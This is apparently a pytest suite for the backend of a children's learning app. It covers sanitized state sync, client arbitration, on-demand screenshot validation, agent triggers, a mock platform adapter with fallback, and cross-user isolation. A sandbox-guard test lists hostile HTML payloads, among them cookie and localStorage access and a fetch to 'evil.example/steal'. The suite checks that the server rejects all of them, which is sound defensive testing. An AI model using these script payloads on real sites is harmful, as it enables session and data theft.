"""阶段 5（目标 #621 / 对齐 #699）后端全面单测与安全验证。

覆盖：
1. 定期/切页静默同步（<8KB 限制、敏感字段剥离、不打断孩子）；
2. 多浏览器 client_id 活跃端仲裁；
3. 按需单张压缩截图（显式请求、冷却防高频 429、未请求拒绝 403、真图魔数校验、大小限制）；
4. 4 类黄金节点主动触发（过关收尾、连错≥2/3次、停顿≥20s、孩子开口导航与现场改题、护眼到点）；
5. 同路平台真实 HTTP 适配层联调（(site_id, user_ref) 专属 Task 创建/复用/410重建 + 断网/401/500优雅降级）；
6. site.json 契约、build_site_zip 打包与 /api/agent/* 工具接口；
7. 核心安全边界（跨用户 404、恶意沙箱 HTML 拦截 422、零凭据/家长锁泄露）。
"""
from __future__ import annotations

import base64
import json
import threading
import zipfile
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from backend.app.main import create_app
from backend.tests.conftest import result
from tools.build_site_zip import build_manifest, write_zip

# 1x1 合法 PNG / JPEG 样本（用于真图魔数校验）
VALID_PNG_B64 = (
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=="
)
VALID_PNG_DATA_URL = f"data:image/png;base64,{VALID_PNG_B64}"
VALID_JPEG_DATA_URL = "data:image/jpeg;base64," + base64.b64encode(b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\xff\xd9").decode()


@pytest.fixture()
def director_client(settings, clock):
    settings.ai_provider = "director"
    settings.bridge_screenshot_cooldown_sec = 10
    app = create_app(settings, clock=clock)
    return TestClient(app), app


@pytest.fixture()
def director_kid(director_client, alice):
    c, _ = director_client
    return c.post("/api/profiles", json={"nickname": "乐乐"}, headers=alice).json()["id"]


def _events(client, headers, pid, after=0):
    return client.get(f"/api/profiles/{pid}/stage/events?after={after}", headers=headers).json()["events"]


def test_silent_sync_sanitizes_and_enforces_8kb_limit(director_client, alice, director_kid):
    c, _ = director_client
    # 静默同步不产生任何打断孩子的舞台指令，且自动清洗敏感字段
    r = c.post(
        f"/api/profiles/{director_kid}/bridge/sync",
        json={
            "client_id": "cli-ipad-1",
            "visibility": "visible",
            "voice_active": False,
            "reason": "periodic",
            "snapshot": {
                "stage_kind": "template",
                "template": "sample_tap",
                "lesson_id": "sample-math-1",
                "cookie": "supai_session=SECRET_SHOULD_STRIP",
                "parent_token": "secret.sig",
                "stage_html_summary": "正常摘要 Bearer SECRET_TOKEN_12345678 结束",
            },
            "recent_actions": [
                {"action": "tap", "lesson_id": "sample-math-1", "token": "strip-me"},
            ],
        },
        headers=alice,
    )
    assert r.status_code == 200
    body = r.json()
    assert body["silent"] is True and body["is_active"] is True
    assert body["snapshot_bytes"] < 8192
    assert "cookie" not in body["snapshot"] and "parent_token" not in body["snapshot"]
    assert "SECRET_TOKEN_12345678" not in json.dumps(body["snapshot"])
    assert "[REDACTED]" in body["snapshot"]["stage_html_summary"]
    assert _events(c, alice, director_kid) == []  # 静默同步绝不发打断指令

    # 超过 8KB 硬上限必须 422 拒绝
    oversized = c.post(
        f"/api/profiles/{director_kid}/bridge/sync",
        json={
            "client_id": "cli-ipad-1",
            "visibility": "visible",
            "snapshot": {"blob": "x" * 9000},
        },
        headers=alice,
    )
    assert oversized.status_code == 422


def test_multi_client_arbitration_prefers_voice_active_visible(director_client, alice, director_kid):
    c, _ = director_client
    # 标签页 A：可见、未开通话
    c.post(
        f"/api/profiles/{director_kid}/bridge/sync",
        json={"client_id": "cli-tab-a", "visibility": "visible", "voice_active": False, "snapshot": {"stage_kind": "image"}},
        headers=alice,
    )
    # 标签页 B：可见、开启语音通话 -> 赢得 active_client_id
    r_b = c.post(
        f"/api/profiles/{director_kid}/bridge/sync",
        json={"client_id": "cli-tab-b", "visibility": "visible", "voice_active": True, "snapshot": {"stage_kind": "template"}},
        headers=alice,
    )
    assert r_b.json()["active_client_id"] == "cli-tab-b"
    # 标签页 C：后台隐藏页同步 -> 不应夺走活跃权，也不覆盖主快照
    r_c = c.post(
        f"/api/profiles/{director_kid}/bridge/sync",
        json={"client_id": "cli-tab-c", "visibility": "hidden", "voice_active": False, "snapshot": {"stage_kind": "companion"}},
        headers=alice,
    )
    assert r_c.json()["active_client_id"] == "cli-tab-b" and r_c.json()["is_active"] is False
    st = c.get(f"/api/profiles/{director_kid}/bridge/status", headers=alice).json()
    assert st["active_client_id"] == "cli-tab-b"
    assert st["snapshot"]["stage_kind"] == "template"
    assert len(st["clients"]) == 3


def test_on_demand_screenshot_lifecycle_and_anti_spam(director_client, alice, director_kid, clock):
    c, _ = director_client
    c.post(
        f"/api/profiles/{director_kid}/bridge/sync",
        json={"client_id": "cli-ipad-shot", "visibility": "visible", "voice_active": True, "snapshot": {"stage_kind": "image"}},
        headers=alice,
    )
    # 1. 未显式请求时擅自上传截图 -> 403 拒绝（禁止高频自发截图）
    unsolicited = c.post(
        f"/api/profiles/{director_kid}/bridge/screenshot",
        json={"request_id": "shot-fake01", "client_id": "cli-ipad-shot", "data_url": VALID_PNG_DATA_URL},
        headers=alice,
    )
    assert unsolicited.status_code == 403

    # 2. Agent 显式请求单张按需截图 -> 下发 capture_snapshot 指令给活跃端
    req = c.post("/api/agent/screenshot", json={"profile_id": director_kid, "reason": "check_stage"}, headers=alice)
    assert req.status_code == 200
    req_id = req.json()["request_id"]
    assert req.json()["target_client_id"] == "cli-ipad-shot"
    evs = _events(c, alice, director_kid)
    assert evs[-1]["command"]["op"] == "stage.act" and evs[-1]["command"]["action"] == "capture_snapshot"
    assert evs[-1]["target_client_id"] == "cli-ipad-shot"

    # 3. 冷却期内连续请求 -> 429 拦截防高频
    spam = c.post("/api/agent/screenshot", json={"profile_id": director_kid, "reason": "spam"}, headers=alice)
    assert spam.status_code == 429

    # 4. 伪装 SVG / 假头 -> 422 拒绝
    fake_svg = "data:image/svg+xml;base64," + base64.b64encode(b"<svg></svg>").decode()
    assert c.post(
        f"/api/profiles/{director_kid}/bridge/screenshot",
        json={"request_id": req_id, "client_id": "cli-ipad-shot", "data_url": fake_svg},
        headers=alice,
    ).status_code == 422
    fake_png = "data:image/png;base64," + base64.b64encode(b"<script>alert(1)</script>").decode()
    assert c.post(
        f"/api/profiles/{director_kid}/bridge/screenshot",
        json={"request_id": req_id, "client_id": "cli-ipad-shot", "data_url": fake_png},
        headers=alice,
    ).status_code == 422

    # 5. 合法 JPEG 上传成功，且同一个 request_id 不可重放
    ok = c.post(
        f"/api/profiles/{director_kid}/bridge/screenshot",
        json={"request_id": req_id, "client_id": "cli-ipad-shot", "data_url": VALID_JPEG_DATA_URL, "width": 640, "height": 400},
        headers=alice,
    )
    assert ok.status_code == 200 and ok.json()["screenshot"]["mime"] == "image/jpeg"
    replay = c.post(
        f"/api/profiles/{director_kid}/bridge/screenshot",
        json={"request_id": req_id, "client_id": "cli-ipad-shot", "data_url": VALID_JPEG_DATA_URL},
        headers=alice,
    )
    assert replay.status_code == 403

    latest = c.get(f"/api/profiles/{director_kid}/bridge/screenshot/latest", headers=alice)
    assert latest.status_code == 200 and latest.json()["request_id"] == req_id


def test_four_golden_triggers_and_director_remix_navigation(director_client, alice, director_kid):
    c, _ = director_client
    # 黄金触发 ①：过关收尾
    r1 = result(c, alice, director_kid, lesson_id="sample-math-1", score=100).json()
    assert len(r1["event_ids"]) == 2
    evs1 = _events(c, alice, director_kid)
    assert evs1[-2]["command"]["op"] == "subtitle.speak" and "乐乐" in evs1[-2]["command"]["text"]
    assert evs1[-1]["command"]["op"] == "stage.act" and evs1[-1]["command"]["action"] == "celebrate"
    cursor = evs1[-1]["id"]

    # 黄金触发 ②a：连错 1 次不打扰；连错 2 次分步高亮引导；连错 3 次/5 次绝不自动强切关卡（仅温和提示）
    r_w1 = c.post(
        f"/api/profiles/{director_kid}/events",
        json={"event": "stage.wrong", "lesson_id": "sample-math-1", "consecutive_wrong": 1, "selected": 6, "expected": 5},
        headers=alice,
    ).json()
    assert r_w1["event_ids"] == []
    r_w2 = c.post(
        f"/api/profiles/{director_kid}/events",
        json={"event": "stage.wrong", "lesson_id": "sample-math-1", "consecutive_wrong": 2, "selected": 6, "expected": 5},
        headers=alice,
    ).json()
    assert len(r_w2["event_ids"]) == 2
    evs2 = _events(c, alice, director_kid, after=cursor)
    assert [e["command"]["op"] for e in evs2] == ["subtitle.speak", "stage.act"]
    assert evs2[1]["command"]["action"] == "highlight_steps"
    cursor = evs2[-1]["id"]

    r_w3 = c.post(
        f"/api/profiles/{director_kid}/events",
        json={"event": "stage.wrong", "lesson_id": "sample-math-1", "consecutive_wrong": 3, "selected": 7, "expected": 5},
        headers=alice,
    ).json()
    assert len(r_w3["event_ids"]) == 2
    evs3 = _events(c, alice, director_kid, after=cursor)
    assert [e["command"]["op"] for e in evs3] == ["subtitle.speak", "stage.act"]
    assert all(e["command"]["op"] != "stage.show" for e in evs3)
    assert evs3[1]["command"]["action"] == "show_hint"
    cursor = evs3[-1]["id"]

    # 黄金触发 ②b：停顿 ≥ 20 秒卡壳
    assert c.post(f"/api/profiles/{director_kid}/events", json={"event": "stage.idle", "idle_sec": 12}, headers=alice).json()["event_ids"] == []
    r_idle = c.post(f"/api/profiles/{director_kid}/events", json={"event": "stage.idle", "lesson_id": "sample-math-1", "idle_sec": 22}, headers=alice).json()
    assert len(r_idle["event_ids"]) == 2
    evs_idle = _events(c, alice, director_kid, after=cursor)
    assert evs_idle[0]["command"]["op"] == "subtitle.speak" and evs_idle[1]["command"]["action"] == "show_hint"
    cursor = evs_idle[-1]["id"]

    # 黄金触发 ③：孩子主动开口 -> 现场改题（换成挖掘机）+ 快速导航（看彩虹图片 / 看视频）
    r_sp1 = c.post(
        f"/api/profiles/{director_kid}/events",
        json={"event": "child.speak", "transcript": "我想换成 4 辆挖掘机数数", "client_id": "cli-ipad-1"},
        headers=alice,
    ).json()
    assert len(r_sp1["event_ids"]) == 2
    evs_sp1 = _events(c, alice, director_kid, after=cursor)
    assert evs_sp1[0]["command"]["op"] == "stage.show" and evs_sp1[0]["command"]["kind"] == "html"
    assert 'data-remix-theme="excavator"' in evs_sp1[0]["command"]["html"]
    assert 'data-remix-target="4"' in evs_sp1[0]["command"]["html"]
    assert "挖掘机" in evs_sp1[1]["command"]["text"]
    cursor = evs_sp1[-1]["id"]

    r_sp2 = c.post(
        f"/api/profiles/{director_kid}/events",
        json={"event": "child.speak", "transcript": "我想看彩虹图片"},
        headers=alice,
    ).json()
    assert len(r_sp2["event_ids"]) == 2
    evs_sp2 = _events(c, alice, director_kid, after=cursor)
    assert evs_sp2[0]["command"]["op"] == "stage.show" and evs_sp2[0]["command"]["kind"] == "image"
    cursor = evs_sp2[-1]["id"]

    r_sp3 = c.post(
        f"/api/profiles/{director_kid}/events",
        json={"event": "child.speak", "transcript": "想看小视频"},
        headers=alice,
    ).json()
    assert len(r_sp3["event_ids"]) == 2
    evs_sp3 = _events(c, alice, director_kid, after=cursor)
    assert evs_sp3[0]["command"]["op"] == "stage.show" and evs_sp3[0]["command"]["kind"] == "video"
    cursor = evs_sp3[-1]["id"]

    # 黄金触发 ④：护眼到点（目标 #1010 严禁发 stage.show 切走当前关，只发温和语音/字幕提示）
    for _ in range(4):
        last_pt = c.post(f"/api/profiles/{director_kid}/playtime", json={"seconds": 300}, headers=alice).json()
    assert last_pt["reached"] is True and last_pt["just_reached"] is True
    evs_eye = _events(c, alice, director_kid, after=cursor)
    assert all(e["command"].get("op") != "stage.show" for e in evs_eye)
    assert evs_eye[0]["command"]["op"] == "subtitle.speak" and evs_eye[0]["command"]["mood"] == "sleepy"

    # 诊断日志应完整记录全部黄金节点
    logs = c.get(f"/api/profiles/{director_kid}/bridge/logs", headers=alice).json()["logs"]
    triggers = {x["trigger_type"] for x in logs}
    assert {"golden_complete", "golden_stuck_wrong", "golden_stuck_idle", "golden_child_speak", "golden_eyecare"} <= triggers


def test_tonglu_adapter_real_http_binding_reuse_recreate_and_fallback(settings, clock, alice, bob):
    """起本地真实 HTTPServer 模拟 #699 平台接口，验证创建/复用/隔离/410重建/500与断网优雅降级。"""
    calls: list[dict] = []
    mode = {"fail_status": None, "expire_once": False, "task_seq": 0}

    class MockTongluHandler(BaseHTTPRequestHandler):
        def log_message(self, fmt, *args):
            return

        def do_POST(self):
            length = int(self.headers.get("Content-Length", "0"))
            raw = self.rfile.read(length).decode("utf-8") if length else "{}"
            body = json.loads(raw) if raw else {}
            calls.append({
                "path": self.path,
                "user": self.headers.get("X-Supai-User"),
                "site": self.headers.get("X-Supai-Site"),
                "has_token": bool(self.headers.get("X-Supai-Token")),
                "body": body,
            })
            if mode["fail_status"]:
                self.send_response(mode["fail_status"])
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(json.dumps({"detail": "simulated platform fault"}).encode())
                return

            if self.path == "/supai/v1/site-agent/tasks":
                mode["task_seq"] += 1
                tid = f"task-u-{mode['task_seq']}"
                self.send_response(201)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(json.dumps({"task_id": tid, "task_no": 5000 + mode["task_seq"], "reused": False}).encode())
                return

            if self.path.endswith("/state"):
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(json.dumps({"ok": True}).encode())
                return

            if self.path.endswith("/events"):
                if mode["expire_once"]:
                    mode["expire_once"] = False
                    self.send_response(410)
                    self.send_header("Content-Type", "application/json")
                    self.end_headers()
                    self.wfile.write(json.dumps({"detail": "task cleared"}).encode())
                    return
                sig = body.get("signal")
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(json.dumps({
                    "commands": [{"op": "subtitle.speak", "text": f"同路专属Agent收到:{sig}", "mood": "happy"}]
                }).encode())
                return

            self.send_response(404)
            self.end_headers()

    srv = HTTPServer(("127.0.0.1", 0), MockTongluHandler)
    port = srv.server_address[1]
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    try:
        settings.ai_provider = "tonglu"
        settings.ai_fallback = "director"
        settings.tonglu_api_base = f"http://127.0.0.1:{port}"
        settings.tonglu_site_id = "site-kids-demo"
        c = TestClient(create_app(settings, clock=clock))

        alice_h = {**alice, "X-Supai-Site": "site-kids-demo", "X-Supai-Token": "tok-secret-alice"}
        bob_h = {**bob, "X-Supai-Site": "site-kids-demo", "X-Supai-Token": "tok-secret-bob"}
        pid_a = c.post("/api/profiles", json={"nickname": "爱丽丝"}, headers=alice_h).json()["id"]
        pid_b = c.post("/api/profiles", json={"nickname": "鲍勃"}, headers=bob_h).json()["id"]

        # 1. Alice 首次静默同步 -> 创建 task-u-1，不返回打断指令
        r_sync = c.post(
            f"/api/profiles/{pid_a}/bridge/sync",
            json={"client_id": "cli-a1", "visibility": "visible", "snapshot": {"stage_kind": "companion"}},
            headers=alice_h,
        )
        assert r_sync.status_code == 200
        assert _events(c, alice_h, pid_a) == []
        # 2. Alice 再次触发黄金节点 -> 复用同一个 task-u-1（不重复建 Task！）
        r_ev = c.post(
            f"/api/profiles/{pid_a}/events",
            json={"event": "child.speak", "transcript": "你好波波", "client_id": "cli-a1"},
            headers=alice_h,
        )
        assert r_ev.status_code == 200 and len(r_ev.json()["event_ids"]) == 1
        assert _events(c, alice_h, pid_a)[-1]["command"]["text"] == "同路专属Agent收到:child.speak"
        create_calls_alice = [x for x in calls if x["path"] == "/supai/v1/site-agent/tasks" and x["user"] == "alice"]
        assert len(create_calls_alice) == 1

        # 3. Bob 独立用户 -> 建独立 task-u-2，严格隔离
        c.post(f"/api/profiles/{pid_b}/events", json={"event": "child.speak", "transcript": "你好"}, headers=bob_h)
        st_a = c.get(f"/api/profiles/{pid_a}/bridge/status", headers=alice_h).json()["tonglu"]
        st_b = c.get(f"/api/profiles/{pid_b}/bridge/status", headers=bob_h).json()["tonglu"]
        assert st_a["task_binding"]["task_id"] == "task-u-1"
        assert st_b["task_binding"]["task_id"] == "task-u-2"
        assert st_a["connected"] is True and st_a["mode"] == "tonglu_live"

        # 4. 旧 Task 返回 410（被 clear/删除）-> 自动重建 task-u-3 并成功投递
        mode["expire_once"] = True
        r_re = c.post(f"/api/profiles/{pid_a}/events", json={"event": "child.speak", "transcript": "重建测试"}, headers=alice_h)
        assert r_re.status_code == 200 and len(r_re.json()["event_ids"]) == 1
        st_a2 = c.get(f"/api/profiles/{pid_a}/bridge/status", headers=alice_h).json()["tonglu"]
        assert st_a2["task_binding"]["task_id"] == "task-u-3"

        # 5. 平台故障 (503) -> 自动优雅降级到本地 DirectorProvider，照常现场改题且不泄露 Token
        mode["fail_status"] = 503
        cursor = _events(c, alice_h, pid_a)[-1]["id"]
        r_fb = c.post(
            f"/api/profiles/{pid_a}/events",
            json={"event": "child.speak", "transcript": "换成消防车数数"},
            headers=alice_h,
        )
        assert r_fb.status_code == 200 and len(r_fb.json()["event_ids"]) == 2
        evs_fb = _events(c, alice_h, pid_a, after=cursor)
        assert evs_fb[0]["command"]["op"] == "stage.show" and 'data-remix-theme="firetruck"' in evs_fb[0]["command"]["html"]
        diag_fb = c.get(f"/api/profiles/{pid_a}/bridge/status", headers=alice_h).json()
        assert diag_fb["tonglu"]["mode"] == "fallback" and diag_fb["tonglu"]["last_http_status"] == 503
        assert "tok-secret-alice" not in json.dumps(diag_fb)

        # 6. 缺 X-Supai-Token -> 同样优雅降级，不报错
        mode["fail_status"] = None
        r_notok = c.post(
            f"/api/profiles/{pid_a}/events",
            json={"event": "child.speak", "transcript": "帮帮我"},
            headers=alice,  # 不带 X-Supai-Token
        )
        assert r_notok.status_code == 200 and len(r_notok.json()["event_ids"]) == 2
    finally:
        srv.shutdown()
        srv.server_close()


def test_agent_apis_security_isolation_and_sandbox_html_guard(director_client, alice, bob, director_kid):
    c, _ = director_client
    # 1. 跨用户隔离：Bob 不能读取/操控 Alice 的档案
    assert c.get(f"/api/profiles/{director_kid}/bridge/status", headers=bob).status_code == 404
    assert c.post(f"/api/profiles/{director_kid}/bridge/sync", json={"client_id": "cli-bob1"}, headers=bob).status_code == 404
    assert c.get(f"/api/agent/state?profile_id={director_kid}", headers=bob).status_code == 404
    assert c.post("/api/agent/navigate", json={"profile_id": director_kid, "scene": "evil"}, headers=bob).status_code == 404
    assert c.post("/api/agent/command", json={"profile_id": director_kid, "command": {"op": "subtitle.speak", "text": "x"}}, headers=bob).status_code == 404
    assert c.post("/api/agent/remix", json={"profile_id": director_kid, "theme": "dino"}, headers=bob).status_code == 404

    # 2. 安全沙箱 HTML 拦截：企图访问 Cookie / localStorage / parent_token / 外联 fetch -> 全部 422 拒绝
    evil_payloads = [
        "<script>alert(document.cookie)</script>",
        "<script>window.parent.document.title='hack'</script>",
        "<script>console.log(localStorage.getItem('x'))</script>",
        "<script>var t='parent_token';</script>",
        "<script>fetch('https://evil.example/steal')</script>",
    ]
    for bad_html in evil_payloads:
        assert c.post("/api/stage/command", json={"profile_id": director_kid, "command": {"op": "stage.show", "kind": "html", "html": bad_html}}, headers=alice).status_code == 422
        assert c.post("/api/agent/command", json={"profile_id": director_kid, "command": {"op": "stage.show", "kind": "html", "html": bad_html}}, headers=alice).status_code == 422
        assert c.post("/api/agent/remix", json={"profile_id": director_kid, "html": bad_html}, headers=alice).status_code == 422

    # 3. 合法 /api/agent/* 全套调用：state + lessons + navigate + remix(模板参数改写) + command
    st = c.get("/api/agent/state", headers=alice)
    assert st.status_code == 200
    st_data = st.json()
    assert st_data["profile"]["id"] == director_kid
    assert "parent_token" not in json.dumps(st_data)

    les = c.get("/api/agent/lessons?kind=template", headers=alice)
    assert les.status_code == 200 and len(les.json()["lessons"]) >= 1

    nav = c.post("/api/agent/navigate", json={"lesson_id": "sample-image-1", "subtitle": "一起看彩虹"}, headers=alice)
    assert nav.status_code == 200 and nav.json()["command"]["kind"] == "image"

    remix_tpl = c.post(
        "/api/agent/remix",
        json={"template": "sample_tap", "target": 3, "args_patch": {"hint": "降难"}, "subtitle": "换 3 个试试"},
        headers=alice,
    )
    assert remix_tpl.status_code == 200
    cmd0 = remix_tpl.json()["commands"][0]
    assert cmd0["kind"] == "template" and cmd0["template"] == "sample_tap" and cmd0["args"]["target"] == 3 and cmd0["args"]["hint"] == "降难"


def test_site_json_contract_and_zip_builder(tmp_path):
    root = Path(__file__).resolve().parents[2]
    site_cfg = json.loads((root / "site.json").read_text("utf-8"))
    # 验证与平台 #699 实际部署规范完全对齐
    perms = set(site_cfg.get("permissions") or [])
    assert {"microphone", "voice:call", "site_agent:task", "site_agent:control"} <= perms
    scopes = site_cfg.get("platform_scopes") or []
    assert all(isinstance(item, dict) and item.get("scope") and item.get("purpose") for item in scopes)
    scope_names = {item["scope"] for item in scopes}
    assert {"profile:read", "tasks:read", "voice:tts", "voice:asr"} <= scope_names
    assert site_cfg["agent"]["voice_default_on"] is True
    assert site_cfg["site_agent"]["binding_scope"] == "per_user"
    assert site_cfg["site_agent"]["state_sync_max_bytes"] == 8192
    assert site_cfg["site_agent"]["screenshot_policy"] == "on_demand_only"
    api_names = {a["name"] for a in site_cfg["api"]}
    assert {"get_stage_state", "list_lessons", "navigate_stage", "stage_command", "remix_lesson", "request_agent_screenshot"} <= api_names
    assert all("{" not in a["path"] and "}" not in a["path"] for a in site_cfg["api"])

    # 验证打包脚本默认即为 full（含 #699 权限）且显式允许时仍支持 compat 与 --all-apis
    m_default = build_manifest(image="ghcr.io/acmol/kids-island-backend:deadbeef")
    assert {"microphone", "voice:call", "site_agent:task", "site_agent:control"} <= set(m_default["permissions"])
    assert all(not a.get("needs_approval") for a in m_default["api"])

    m_compat = build_manifest(
        image="ghcr.io/acmol/kids-island-backend:deadbeef",
        mode="compat",
        allow_strip_permissions=True,
    )
    assert all(not a.get("needs_approval") for a in m_compat["api"])
    assert m_compat["backend"]["env"]["KIDS_AI_PROVIDER"] == "tonglu"
    assert m_compat["backend"]["env"]["KIDS_AI_FALLBACK"] == "director"
    zpath = write_zip(m_default, tmp_path / "site.zip")
    with zipfile.ZipFile(zpath) as zf:
        assert zf.namelist() == ["site.json"]  # 绝不包含 index.html 覆盖后端前端

    m_full = build_manifest(image="ghcr.io/acmol/kids-island-backend:deadbeef", mode="full", safe_api_only=False)
    assert {"microphone", "voice:call", "site_agent:task", "site_agent:control"} <= set(m_full["permissions"])
    assert len(m_full["api"]) >= 10
    m_full_safe = build_manifest(image="ghcr.io/acmol/kids-island-backend:deadbeef", mode="full", safe_api_only=True)
    assert {"microphone", "voice:call", "site_agent:task", "site_agent:control"} <= set(m_full_safe["permissions"])
    assert all(not a.get("needs_approval") for a in m_full_safe["api"]) and len(m_full_safe["api"]) >= 5
